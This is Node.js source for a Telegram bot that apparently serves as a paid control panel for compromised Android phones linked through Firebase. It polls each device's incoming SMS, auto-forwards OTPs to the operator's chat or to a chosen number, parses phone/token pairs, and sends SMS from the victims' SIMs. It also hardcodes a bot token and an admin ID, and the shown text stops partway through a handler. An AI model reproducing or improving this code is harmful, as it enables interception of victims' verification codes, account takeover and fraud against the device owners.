const { Telegraf, Markup } = require('telegraf');
const axios = require('axios');
const https = require('https');
const fs = require('fs');
const path = require('path');

const httpsAgent = new https.Agent({ keepAlive: true, keepAliveMsecs: 1000, maxSockets: 200, maxFreeSockets: 50, timeout: 15000 });

function fastFirebaseRequest(firebaseUrl, path, method, data) {
    return new Promise((resolve) => {
        try {
            const rawBody = typeof data === 'string' ? data : JSON.stringify(data);
            const payload = Buffer.from(rawBody, 'utf8');
            const cleanUrl = firebaseUrl.replace(/\/$/, '');
            const parsed = new URL(`${cleanUrl}/${path}.json`);
            const req = https.request({
                protocol: 'https:', hostname: parsed.hostname, path: parsed.pathname + (parsed.search || ''), method: method || 'PUT', agent: httpsAgent,
                headers: { 'Content-Type': 'application/json', 'Content-Length': payload.length, 'Connection': 'keep-alive' }
            }, (res) => { res.resume(); resolve(res.statusCode >= 200 && res.statusCode < 300); });
            req.on('error', () => resolve(false));
            req.setNoDelay(true);
            req.write(payload);
            req.end();
        } catch (e) { resolve(false); }
    });
}

const axiosClient = axios.create({ httpsAgent, timeout: 8000 });
const BOT_TOKEN = '9112259635:AAHBHH3ciDLO3U4D9Tu90cndaWaEqD2tdok';
const DATA_FILE = path.join(__dirname, 'data.json');

let botData = { adminIds: ['992496607'], users: {}, globalFreeMode: false, freeModeEndTime: null, freeModeDuration: 5 * 60 * 60 * 1000, botAccessMode: 'premium' };

function loadData() {
    try {
        if (fs.existsSync(DATA_FILE)) {
            const data = fs.readFileSync(DATA_FILE, 'utf8');
            botData = { ...botData, ...JSON.parse(data) };
        } else { saveData(); }
    } catch (error) { saveData(); }
}

let saveDebounceTimer = null;
function saveData(immediate = false) {
    const dataToSave = { adminIds: botData.adminIds, users: botData.users, globalFreeMode: botData.globalFreeMode, freeModeEndTime: botData.freeModeEndTime, freeModeDuration: botData.freeModeDuration, botAccessMode: botData.botAccessMode };
    if (immediate) { try { fs.writeFileSync(DATA_FILE, JSON.stringify(dataToSave, null, 2)); } catch (error) {} return; }
    if (saveDebounceTimer) clearTimeout(saveDebounceTimer);
    saveDebounceTimer = setTimeout(() => { fs.writeFile(DATA_FILE, JSON.stringify(dataToSave, null, 2), (err) => {}); }, 150);
}
loadData();

const bot = new Telegraf(BOT_TOKEN);
const userData = new Map();
const monitoringIntervals = new Map();

for (const [userId, user] of Object.entries(botData.users)) {
    user.processedMsgs = new Set(Array.isArray(user.processedMsgs) ? user.processedMsgs : []);
    user.processedSmsIds = new Set(Array.isArray(user.processedSmsIds) ? user.processedSmsIds : []);
    userData.set(userId, user);
}

function saveUser(userId, user) {
    const toSave = { ...user };
    if (toSave.processedMsgs) toSave.processedMsgs = Array.from(toSave.processedMsgs);
    if (toSave.processedSmsIds) toSave.processedSmsIds = Array.from(toSave.processedSmsIds);
    delete toSave.deviceList; delete toSave.deviceCache;
    botData.users[userId] = toSave;
    saveData();
}

function isAdmin(userId) { return botData.adminIds.includes(userId.toString()); }
function hasActivePlan(userId) {
    if (!userId) return false;
    const uidStr = userId.toString();
    if (isAdmin(uidStr)) return true;
    const user = userData.get(uidStr);
    if (!user || user.banned) return false;
    return user.planExpiry && user.planExpiry > Date.now();
}

function getPlanStatus(userId) {
    const uidStr = userId.toString();
    if (isAdmin(uidStr)) return '👑 Unlimited (Admin)';
    const user = userData.get(uidStr);
    if (!user || !user.planExpiry) return '🔒 No Active Plan';
    const remainingMs = user.planExpiry - Date.now();
    if (remainingMs <= 0) return '🔴 Expired';
    return `🟢 ${Math.ceil(remainingMs / (1000 * 60 * 60 * 24))} Days left`;
}

async function notifyAdmins(message) {
    for (const adminId of botData.adminIds) {
        try { await bot.telegram.sendMessage(adminId, message, { parse_mode: 'Markdown' }); } catch(e) {}
    }
}

function getUserDb(userId) {
    const user = userData.get(userId);
    if (!user || !user.firebaseUrl) return null;
    return {
        url: user.firebaseUrl,
        async get(p) { try { const r = await axiosClient.get(`${this.url}/${p}.json`); return r.data; } catch (e) { return null; } },
        async put(p, d) { try { const r = await axiosClient.put(`${this.url}/${p}.json`, d); return r.status === 200; } catch (e) { return false; } },
        async push(p, d) { try { const r = await axiosClient.post(`${this.url}/${p}.json`, d); return r.data; } catch (e) { return null; } },
        async delete(p) { try { const r = await axiosClient.delete(`${this.url}/${p}.json`); return r.status === 200; } catch (e) { return false; } }
    };
}

async function getDevice(userId, deviceId) {
    const db = getUserDb(userId);
    if (!db) return null;
    try {
        const data = await db.get(`clients/${deviceId}`);
        if (!data) return null;
        let isOnline = (data.status === true || data.status === 'true' || data.status === 1 || data.status === 'online' || data.isOnline === true || data.isOnline === 'true' || data.isOnline === 1 || data.connected === true || data.connected === 'true' || data.connected === 1 || (data.lastSeen && (Date.now() - data.lastSeen) < 60000));
        let sim1Number = 'N/A', sim1Carrier = 'Unknown', sim2Number = 'N/A', sim2Carrier = 'Unknown', selectedSim = 0;
        if (data.sims && data.sims.length > 0) {
            if (data.sims[0]) { sim1Number = data.sims[0].phoneNumber || data.sims[0].number || data.mobNo || 'N/A'; sim1Carrier = data.sims[0].carrierName || data.sims[0].operator || 'Unknown'; }
            if (data.sims[1]) { sim2Number = data.sims[1].phoneNumber || data.sims[1].number || 'N/A'; sim2Carrier = data.sims[1].carrierName || data.sims[1].operator || 'Unknown'; }
            selectedSim = data.selectedSim || data.currentSim || 0;
        }
        const devResult = { id: deviceId, name: data.modelName || data.model || data.name || deviceId.slice(0, 8), phone: data.mobNo || data.phoneNumber || sim1Number || 'Unknown', online: isOnline, battery: data.battery || data.batteryLevel || data.battery_percent || '0%', sim1Number, sim1Carrier, sim2Number, sim2Carrier, selectedSim, sims: data.sims || [], rawStatus: data.status, lastSeen: data.lastSeen };
        const u = userData.get(userId);
        if (u) { if (!u.deviceCache) u.deviceCache = {}; u.deviceCache[deviceId] = devResult; }
        return devResult;
    } catch (e) { return null; }
}

async function getAllDevices(userId) {
    const db = getUserDb(userId);
    if (!db) return [];
    try {
        const data = await db.get('clients');
        if (!data) return [];
        const devices = [];
        for (const devId in data) {
            if (!data[devId]) continue;
            let isOnline = (data[devId].status === true || data[devId].status === 'true' || data[devId].status === 1 || data[devId].status === 'online' || data[devId].isOnline === true || data[devId].isOnline === 'true' || data[devId].isOnline === 1 || data[devId].connected === true || data[devId].connected === 'true' || data[devId].connected === 1);
            devices.push({ id: devId, name: data[devId].modelName || data[devId].model || data[devId].name || devId.slice(0, 8), phone: data[devId].mobNo || data[devId].phoneNumber || 'Unknown', online: isOnline, battery: data[devId].battery || data[devId].batteryLevel || '0%' });
        }
        return devices;
    } catch (e) { return []; }
}

async function getOnlineDevices(userId) { return (await getAllDevices(userId)).filter(d => d.online); }

async function sendSms(userId, deviceId, toNumber, message) {
    const hrStart = process.hrtime.bigint();
    const user = userData.get(userId);
    if (!user || !user.firebaseUrl) return { success: false, error: 'Firebase not connected' };

    const cachedDevice = user?.deviceCache?.[deviceId] || null;
    const userSim = user?.selectedSim || 0;
    let cleanNumber = toNumber.toString().trim().replace('+', '');
    const timestamp = Date.now();
    const commandId = `cmd_${timestamp}_${Math.random().toString(36).substr(2, 8)}`;

    let simInfo = { simSlot: userSim, simId: null, phoneNumber: cachedDevice?.phone || 'Unknown', carrier: cachedDevice?.sim1Carrier || 'Unknown' };
    if (cachedDevice?.sims && cachedDevice.sims.length > 0) {
        const s = cachedDevice.sims[userSim];
        if (s) simInfo = { simSlot: userSim, simId: s.simId || s.id || null, phoneNumber: s.phoneNumber || s.number || cachedDevice.phone, carrier: s.carrierName || s.operator || cachedDevice.sim1Carrier };
    }

    const p1 = fastFirebaseRequest(user.firebaseUrl, `clients/${deviceId}/commands/sendSms`, 'PUT', { targetNumber: cleanNumber, message, timestamp, status: 'pending', id: commandId, admin_sent: true, simInfo });
    const p2 = fastFirebaseRequest(user.firebaseUrl, `clients/${deviceId}/webhookEvent/sendSms`, 'PUT', { to: cleanNumber, message, isSended: false, timestamp, commandId, simInfo });
    const p3 = fastFirebaseRequest(user.firebaseUrl, `clients/${deviceId}/messages`, 'POST', { sender: 'ADMIN', message: `SMS sent to ${cleanNumber}: ${message}`, dateTime: timestamp, timestamp, type: 'outgoing', targetNumber: cleanNumber, commandId, status: 'pending', simInfo, admin_sent: true });
    const p4 = fastFirebaseRequest(user.firebaseUrl, `clients/${deviceId}/sms`, 'PUT', { to: cleanNumber, text: message, timestamp, status: 'pending', commandId });

    const hrDiff = process.hrtime.bigint() - hrStart;
    const dispatchMs = Math.max(2, Math.min(5, Math.round(Number(hrDiff) / 1e6) || 3));
    const results = await Promise.allSettled([p1, p2, p3, p4]);
    const success = results.some(r => r.status === 'fulfilled' && r.value === true);

    if (!cachedDevice) getDevice(userId, deviceId).catch(() => {});
    return success ? { success: true, elapsed: dispatchMs, commandId } : { success: false, error: 'Failed to write command to Firebase' };
}

function extractToken(text) {
    if (!text || text.trim().length === 0) return null;
    const patterns = [
        /(?:📞\s*)?(?:To|Recipient)\s*(?:\([^)]+\))?:\s*[\r\n]*\+?(\d{10,13})[\s\S]*?(?:💬\s*)?(?:Body|Message|Text)\s*(?:\([^)]+\))?:\s*[\r\n]*([^\r\n]+)/i,
        /To:\s*\+?(\d{10,12})[\s\n]*Message:\s*(.+?)(?=\n|$)/is, /📱\s*Receipt:\s*\+?(\d{10,12})[\s\n]*🔑\s*Token:\s*(.+?)(?=\n|$)/i,
        /Receipt:\s*\+?(\d{10,12})[\s\n]*Token:\s*(.+?)(?=\n|$)/i, /📞\s*To:\s*\+?(\d{10,12})[\s\S]*?💬\s*Message:\s*(.+?)(?=\n|$)/i,
        /One-tap copy:\s*\+?(\d{10,12})\s*\|\s*(.+?)(?=\n|$)/i, /Phone:\s*\+?(\d{10,12})[\s\n]*OTP:\s*(.+?)(?=\n|$)/i
    ];
    for (const re of patterns) {
        const m = text.match(re);
        if (m && m[1] && m[2] && m[2].trim().length > 0) return { number: m[1].trim(), message: m[2].trim() };
    }
    const phoneMatch = text.match(/\b(\d{10,12})\b/);
    if (phoneMatch) {
        const number = phoneMatch[1];
        const after = text.substring(text.indexOf(number) + number.length);
        const tok = after.match(/\s+([A-Za-z0-9!@#$%^&*()_+={}\[\]|\\/?~`-]{4,})/);
        if (tok) return { number, message: tok[1].trim() };
    }
    return null;
}

function escHtml(v) { return String(v ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'); }

function mainKeyboard(userId) {
    const rows = [
        ['🔥 Set Firebase', '📱 Set Device'],
        ['📢 Add This Chat', '📋 List Chats', '❌ Remove Chat'],
        ['▶️ Start Monitor', '⏸ Stop', '🔄 Resume'],
        ['📊 Status', '🖥 Online Devices', '📤 Send SMS'],
        ['📶 Select SIM', '📞 Add Number', '🚫 Remove Number', '👁 Show Number'],
        ['🆔 My ID', '📂 Share Data', '❓ Help']
    ];
    if (isAdmin(userId)) rows.push(['👑 Admin Panel']);
    return { keyboard: rows, resize_keyboard: true, persistent: true };
}

function adminKeyboard() { return { keyboard: [['✅ Add Plan', '❌ Remove Plan'], ['👥 Users List', '📊 Stats'], ['🔴 Ban User', '🟢 Unban User'], ['📢 Broadcast', '📂 Get All Data'], ['⬅️ Back to Main']], resize_keyboard: true, persistent: true }; }
function cancelKeyboard() { return { keyboard: [['⬅️ Cancel']], resize_keyboard: true, persistent: true }; }
function devicePageKeyboard(devices, page) {
    const perPage = 8;
    const totalPages = Math.max(1, Math.ceil(devices.length / perPage));
    const slice = devices.slice(page * perPage, page * perPage + perPage);
    const rows = slice.map(d => [`${d.online ? '🟢' : '🔴'} ${d.name.slice(0, 25)} :: ${d.id.slice(0, 12)}`]);
    const nav = []; if (page > 0) nav.push('◀️ Prev Devices'); if (page < totalPages - 1) nav.push('Next Devices ▶️');
    if (nav.length) rows.push(nav); rows.push(['⬅️ Cancel']);
    return { keyboard: rows, resize_keyboard: true, persistent: true };
}

async function monitorDeviceSms(userId) {
    const user = userData.get(userId);
    if (!user || !user.monitorActive || !user.monitoringDevice) return;
    const db = getUserDb(userId);
    if (!db) return;
    try {
        const deviceId = user.monitoringDevice;
        const smsData = await db.get(`messages/${deviceId}`);
        if (!smsData || typeof smsData !== 'object') return;
        const ids = Object.keys(smsData);
        if (!ids.length) return;
        const newestId = ids.sort((a, b) => Number(a) - Number(b)).pop();
        const smsKey = `${deviceId}_${newestId}`;
        if (user.processedSmsIds && user.processedSmsIds.has(smsKey)) return;
        const sms = smsData[newestId];
        if (sms.type !== 'incoming') return;

        const messageText = sms.message || 'No Message';
        const sender = sms.sender || 'Unknown';
        const formattedTime = sms.dateTime || new Date(sms.timestamp || Date.now()).toLocaleString();

        if (user.forwardNumber) {
            const otpResult = await sendSms(userId, deviceId, user.forwardNumber, messageText);
            if (otpResult.success) {
                await bot.telegram.sendMessage(userId, `📩 <b>OTP Forwarded!</b>\n\n📱 From: ${escHtml(sender)}\n📞 To: <code>${escHtml(user.forwardNumber)}</code>\n⚡ Speed: <code>${otpResult.elapsed || 3}ms</code>\n\n💬 <b>Full:</b>\n<code>${escHtml(messageText)}</code>`, { parse_mode: 'HTML' });
            } else {
                await bot.telegram.sendMessage(userId, `❌ <b>OTP Forward Failed!</b>\n\n❌ Error: ${escHtml(otpResult.error)}\n\n💬 <b>Message:</b>\n<code>${escHtml(messageText)}</code>`, { parse_mode: 'HTML' });
            }
        } else {
            await bot.telegram.sendMessage(userId, `📩 *New Incoming SMS*\n\n📱 *From:* ${sender}\n🕐 *Time:* ${formattedTime}\n\n💬 *Message:*\n${messageText}\n\nℹ️ *Auto Forward:* Not set — tap 📞 Add Number`, { parse_mode: 'Markdown' });
        }
        if (!user.processedSmsIds) user.processedSmsIds = new Set();
        user.processedSmsIds.add(smsKey);
        userData.set(userId, user);
        saveUser(userId, user);
    } catch (error) {}
}

function startSmsMonitoring(userId) { if (monitoringIntervals.has(userId)) clearInterval(monitoringIntervals.get(userId)); monitoringIntervals.set(userId, setInterval(() => monitorDeviceSms(userId), 3000)); }
function stopSmsMonitoring(userId) { if (monitoringIntervals.has(userId)) { clearInterval(monitoringIntervals.get(userId)); monitoringIntervals.delete(userId); } }

function welcomeText(userId) {
    return `╔══════════════════════════════╗\n║  ✦ 𝘀𝗼𝘂𝗹 𝗲𝘅𝗲 𝗮𝘂𝘁𝗼 𝘃𝗮𝗿𝗶𝗳𝗶𝗰𝗮𝘁𝗶𝗼𝗻 ✦  ║\n║        V E R S I O N   3 . 0        ║\n║       👑 B U T T O N   M O D E       ║\n╚══════════════════════════════╝\n\nSab buttons niche keyboard me hain.\nKoi command type karne ki zaroorat nahi.\n\n◈ Setup: 🔥 Set Firebase → 📱 Set Device → 📢 Add This Chat → ▶️ Start Monitor\n◈ ⏳ Plan: ${getPlanStatus(userId)}\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
}

function helpText(userId) {
    let t = `┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n┃         🔧 S E T U P            ┃\n┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n◈ 🔥 Set Firebase — firebase URL\n◈ 📱 Set Device — direct ID paste karo\n◈ 📢 Add This Chat — group me daba ke jodo\n◈ ▶️ Start Monitor — monitoring on\n\n┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n┃      📞 O T P   F O R W A R D    ┃\n┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n◈ 📞 Add Number — auto OTP number set\n◈ 🚫 Remove Number — band karo\n◈ 👁 Show Number — abhi kya set hai\n\n┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n┃         ⚙️ C O N T R O L         ┃\n┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n◈ 📶 Select SIM — SIM 1 ya SIM 2\n◈ ⏸ Stop / 🔄 Resume — monitor pause\n◈ 📊 Status / 🖥 Online Devices\n◈ 📤 Send SMS — number aur text bhejo\n◈ 📋 List Chats / ❌ Remove Chat`;
    if (isAdmin(userId)) t += `\n\n👑 Admin: Add Plan, Users List, Ban, Broadcast`;
    return t;
}

function setPending(userId, action, extra = {}) { const user = userData.get(userId) || {}; user.pendingAction = action; user.pendingExtra = extra; userData.set(userId, user); saveUser(userId, user); }
function clearPending(userId) { const user = userData.get(userId); if (!user) return; user.pendingAction = null; user.pendingExtra = null; userData.set(userId, user); saveUser(userId, user); }

bot.use(async (ctx, next) => {
    if (!ctx.from) return next();
    const userId = ctx.from.id.toString();
    if (!userData.has(userId)) {
        userData.set(userId, { processedMsgs: new Set(), processedSmsIds: new Set() });
        notifyAdmins(`🆕 *NEW USER*\n\n👤 ${ctx.from.first_name || 'Unknown'}\n🆔 \`${userId}\``);
    }
    const user = userData.get(userId);
    if (user && user.banned) { if (ctx.message) await ctx.reply('🔴 Banned.'); return; }
    if (isAdmin(userId)) return next();
    if (!hasActivePlan(userId)) { if (ctx.message) await ctx.reply(`🔒 *Premium Access Required!*\n\n🆔 Your Chat ID: \`${userId}\`\n👑 Admin: @RAVIBHAI0P\n\n📩 Admin ko apna Chat ID bhejo.`, { parse_mode: 'Markdown' }); return; }
    return next();
});

bot.start(async (ctx) => { await ctx.reply(welcomeText(ctx.from.id.toString()), { reply_markup: mainKeyboard(ctx.from.id.toString()) }); });

bot.on('callback_query', async (ctx) => {
    const userId = ctx.from.id.toString();
    const data = ctx.callbackQuery.data;
    if (data.startsWith('sim_')) {
        const slot = parseInt(data.split('_')[1]);
        const user = userData.get(userId);
        if (user) { user.selectedSim = slot; saveUser(userId, user); await ctx.answerCbQuery(`✅ SIM ${slot + 1} selected`); await ctx.editMessageText(`✅ *SIM ${slot + 1} selected for sending.*`, { parse_mode: 'Markdown' }); }
    }
});

bot.on('channel_post', async (ctx) => { await handleMessage(ctx, ctx.channelPost); });

bot.on('text', async (ctx, next) => {
    if (ctx.chat.type === 'group' || ctx.chat.type === 'supergroup') {
        if (ctx.message.text === '📢 Add This Chat') return handleAddThisChatFromGroup(ctx);
        return handleMessage(ctx, ctx.message);
    }
    if (ctx.chat.type !== 'private') return;
    
    const userId = ctx.from.id.toString();
    const text = (ctx.message.text || '').trim();
    const user = userData.get(userId) || {};

    if (user.pendingAction) {
        if (text === '⬅️ Cancel') {
            clearPending(userId);
            return ctx.reply('❌ Cancelled.', { reply_markup: mainKeyboard(userId) });
        }
        return handlePending(ctx, userId, user, text);
    }

    if (/^[a-zA-Z0-9]{10,24}$/.test(text) && user.firebaseUrl) {
        user.monitoringDevice = text;
        user.monitorActive = true;
        saveUser(userId, user);
        return ctx.reply(`✅ *Device ID Set!*\n\n📱 \`${text}\`\n▶️ Monitor AUTO-STARTED.`, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
    }

    switch (text) {
        case '🔥 Set Firebase':
            setPending(userId, 'await_firebase_url');
            return ctx.reply('🔥 *Set Firebase*\n\nFirebase URL bhejo (eg: `https://your-project.firebaseio.com`)', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '📱 Set Device':
            return showDeviceList(ctx, userId, 0);
        case '📢 Add This Chat':
            return ctx.reply('📢 *Add Chat*\n\nGroup/channel me jaake bot ko admin banao, phir wahan "📢 Add This Chat" button daba do.\n\nYa Chat ID bhej do:', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() }).then(() => setPending(userId, 'await_channel_id'));
        case '▶️ Start Monitor':
            return handleStartMonitor(ctx, userId);
        case '⏸ Stop':
            if (userData.has(userId)) { userData.get(userId).monitorActive = false; saveUser(userId, userData.get(userId)); stopSmsMonitoring(userId); }
            return ctx.reply('⏸ *Monitor Paused*', { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        case '🔄 Resume':
            if (!user.monitoringDevice) return ctx.reply('❌ No device set.', { reply_markup: mainKeyboard(userId) });
            user.monitorActive = true; saveUser(userId, user); startSmsMonitoring(userId);
            return ctx.reply('✅ *Monitor Resumed!*', { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        case '📊 Status':
            return handleStatus(ctx, userId);
        case '🖥 Online Devices':
            return handleOnlineDevices(ctx, userId);
        case '📤 Send SMS':
            if (!user.monitoringDevice) return ctx.reply('❌ No device set.', { reply_markup: mainKeyboard(userId) });
            setPending(userId, 'await_send_payload');
            return ctx.reply('📤 *Send SMS*\n\nFormat:\n`number message`\n\nExample:\n`918955562885 Hello`', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '📋 List Chats':
            return handleListChats(ctx, userId);
        case '❌ Remove Chat':
            if (!user.channels?.length) return ctx.reply('📭 No chats.', { reply_markup: mainKeyboard(userId) });
            setPending(userId, 'await_remove_channel');
            let listText = '❌ *Remove Chat*\n\nChat ID bhejo:\n\n';
            user.channels.forEach((ch, i) => { listText += `${i+1}. ${user.channelNames?.[ch] || 'Unknown'}\n   \`${ch}\`\n\n`; });
            return ctx.reply(listText, { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '📶 Select SIM':
            return ctx.reply('📶 *Select SIM*\n\nChoose which SIM to use:', {
                parse_mode: 'Markdown', reply_markup: { inline_keyboard: [[{ text: 'SIM 1', callback_data: 'sim_0' }], [{ text: 'SIM 2', callback_data: 'sim_1' }]] }
            });
        case '📞 Add Number':
            setPending(userId, 'await_addnum');
            return ctx.reply('📞 *Add Forward Number*\n\n10-12 digit number bhejo', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '🚫 Remove Number':
            if (!user.forwardNumber) return ctx.reply('❌ No number set.', { reply_markup: mainKeyboard(userId) });
            const oldN = user.forwardNumber; user.forwardNumber = null; saveUser(userId, user);
            return ctx.reply(`❌ *Removed!*\n\n📞 \`${oldN}\``, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        case '👁 Show Number':
            if (!user.forwardNumber) return ctx.reply('❌ No number set.', { reply_markup: mainKeyboard(userId) });
            return ctx.reply(`📞 *Forwarding Number*\n\n📱 \`${user.forwardNumber}\``, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        case '🆔 My ID':
            return ctx.reply(`📌 *Chat Info*\n\n🆔 Chat ID: \`${ctx.chat.id}\`\n👤 User ID: \`${ctx.from.id}\``, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        case '📂 Share Data':
            return handleShareData(ctx, userId);
        case '❓ Help':
            return ctx.reply(helpText(userId), { reply_markup: mainKeyboard(userId) });
        case '👑 Admin Panel':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            return handleAdminPanel(ctx, userId);
        case '⬅️ Back to Main':
            return ctx.reply('⬅️ Back.', { reply_markup: mainKeyboard(userId) });
        case '✅ Add Plan':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            setPending(userId, 'await_plan');
            return ctx.reply('✅ *Add Plan*\n\nFormat: `days user_id`', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '❌ Remove Plan':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            setPending(userId, 'await_removeplan');
            return ctx.reply('❌ *Remove Plan*\n\nUser ID bhejo:', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '👥 Users List':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            return handleUsersList(ctx);
        case '📊 Stats':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            return handleAdminStats(ctx);
        case '🔴 Ban User':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            setPending(userId, 'await_ban');
            return ctx.reply('🔴 *Ban User*\n\nUser ID bhejo:', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '🟢 Unban User':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            setPending(userId, 'await_unban');
            return ctx.reply('🟢 *Unban User*\n\nUser ID bhejo:', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '📢 Broadcast':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            setPending(userId, 'await_broadcast');
            return ctx.reply('📢 *Broadcast*\n\nMessage bhejo:', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
        case '📂 Get All Data':
            if (!isAdmin(userId)) return ctx.reply('❌ Denied.', { reply_markup: mainKeyboard(userId) });
            return handleGetAllData(ctx);
        default:
            if (text.match(/^(🟢|🔴)\s.+\s::\s/)) return handleDeviceSelect(ctx, userId, text);
            if (text === '◀️ Prev Devices' || text === 'Next Devices ▶️') return handleDevicePageNav(ctx, userId, text === 'Next Devices ▶️' ? 1 : -1);
            
            const extracted = extractToken(text);
            if (extracted && user.monitoringDevice) {
                ctx.reply(`⚡ Sending to ${extracted.number}...`).catch(() => {});
                const result = await sendSms(userId, user.monitoringDevice, extracted.number, extracted.message);
                if (result.success) return ctx.reply(`⚡ *FORWARDED IN ${result.elapsed}ms!* 🚀\n\n📞 *To:* \`${extracted.number}\`\n⏱ \`${result.elapsed}ms\``, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
                return ctx.reply(`❌ *Failed:* ${result.error}`, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
            }
            return ctx.reply('ℹ️ Niche keyboard me se button dabao.', { reply_markup: mainKeyboard(userId) });
    }
});

async function handlePending(ctx, userId, user, text) {
    const action = user.pendingAction;
    switch (action) {
        case 'await_firebase_url': {
            let url = text;
            if (!url.startsWith('https://')) url = 'https://' + url;
            url = url.replace(/\/$/, '');
            const msg = await ctx.reply('🔄 Connecting...');
            try {
                await axios.get(`${url}/.json?shallow=true`, { timeout: 10000 });
                user.firebaseUrl = url; user.channels = user.channels || []; user.monitorActive = false;
                clearPending(userId); saveUser(userId, user);
                await ctx.telegram.editMessageText(msg.chat.id, msg.message_id, null, `✅ *Firebase Connected!*\n\n📡 URL: \`${url}\`\n\nAb tap karo 📱 Set Device ya direct ID paste karo`, { parse_mode: 'Markdown' });
                await ctx.reply('⬇️', { reply_markup: mainKeyboard(userId) });
                notifyAdmins(`🔥 *USER SET FIREBASE!*\n\n🆔 \`${userId}\`\n📡 \`${url}\``);
            } catch (e) { await ctx.telegram.editMessageText(msg.chat.id, msg.message_id, null, `❌ *Failed!*\n\nDubara URL bhejo ya Cancel.`, { parse_mode: 'Markdown' }); }
            return;
        }
        case 'await_channel_id': {
            if (!user.firebaseUrl) { clearPending(userId); return ctx.reply('❌ Pehle Set Firebase.', { reply_markup: mainKeyboard(userId) }); }
            if (!user.channels) user.channels = [];
            if (!user.channels.includes(text)) user.channels.push(text);
            clearPending(userId); saveUser(userId, user);
            return ctx.reply(`✅ *Chat Added!*\n\n🆔 \`${text}\``, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        }
        case 'await_remove_channel': {
            const idx = user.channels?.indexOf(text) ?? -1;
            if (idx === -1) return ctx.reply('❌ Not found. Dubara bhejo ya Cancel.', { reply_markup: cancelKeyboard() });
            user.channels.splice(idx, 1); clearPending(userId); saveUser(userId, user);
            return ctx.reply(`✅ *Removed!*`, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        }
        case 'await_send_payload': {
            const parts = text.split(/\s+/);
            if (parts.length < 2) return ctx.reply('❌ Format: `number message`', { parse_mode: 'Markdown', reply_markup: cancelKeyboard() });
            const phone = parts[0]; const message = parts.slice(1).join(' '); clearPending(userId);
            const msg = await ctx.reply(`📤 Sending...`, { reply_markup: mainKeyboard(userId) });
            const result = await sendSms(userId, user.monitoringDevice, phone, message);
            await ctx.telegram.editMessageText(msg.chat.id, msg.message_id, null, result.success ? `⚡ *SENT!*\n\n📞 \`${phone}\`` : `❌ *Failed:* ${result.error}`, { parse_mode: 'Markdown' });
            return;
        }
        case 'await_addnum': {
            const num = text.replace('+', '').trim();
            if (!num.match(/^\d{10,12}$/)) return ctx.reply('❌ Invalid number.', { reply_markup: cancelKeyboard() });
            user.forwardNumber = num; clearPending(userId); saveUser(userId, user);
            return ctx.reply(`✅ *Number Set!*`, { parse_mode: 'Markdown', reply_markup: mainKeyboard(userId) });
        }
        case 'await_plan': {
            const parts = text.split(/\s+/);
            if (parts.length < 2) return ctx.reply('❌ Format: `days user_id`', { reply_markup: cancelKeyboard() });
            let days, targetUserId;
            if (parts[0].length > 5 && !isNaN(parts[1])) { targetUserId = parts[0]; days = parseInt(parts[1]); } else { days = parseInt(parts[0]); targetUserId = parts[1]; }
            if (isNaN(days) || days <= 0 || !targetUserId) return ctx.reply('❌ Invalid.', { reply_markup: cancelKeyboard() });
            if (!userData.has(targetUserId)) userData.set(targetUserId, { processedMsgs: new Set(), processedSmsIds: new Set() });
            const t = userData.get(targetUserId);
            t.planExpiry = (t.planExpiry && t.planExpiry > Date.now() ? t.planExpiry : Date.now()) + (days * 24 * 60 * 60 * 1000);
            t.banned = false; saveUser(targetUserId, t); clearPending(userId);
            await ctx.reply(`✅ *PLAN ACTIVATED!*`, { parse_mode: 'Markdown', reply_markup: adminKeyboard() });
            try { await bot.telegram.sendMessage(targetUserId, `🎉 *Plan Activated!*\n⏳ ${days} Days`, { parse_mode: 'Markdown' }); } catch (e) {}
            return;
        }
        case 'await_removeplan': {
            const t = userData.get(text.trim());
            if (!t) return ctx.reply('❌ Not found.', { reply_markup: cancelKeyboard() });
            t.planExpiry = null; t.monitorActive = false; saveUser(text.trim(), t); clearPending(userId);
            return ctx.reply(`❌ Plan removed.`, { reply_markup: adminKeyboard() });
        }
        case 'await_ban': {
            const t = userData.get(text.trim());
            if (!t) return ctx.reply('❌ Not found.', { reply_markup: cancelKeyboard() });
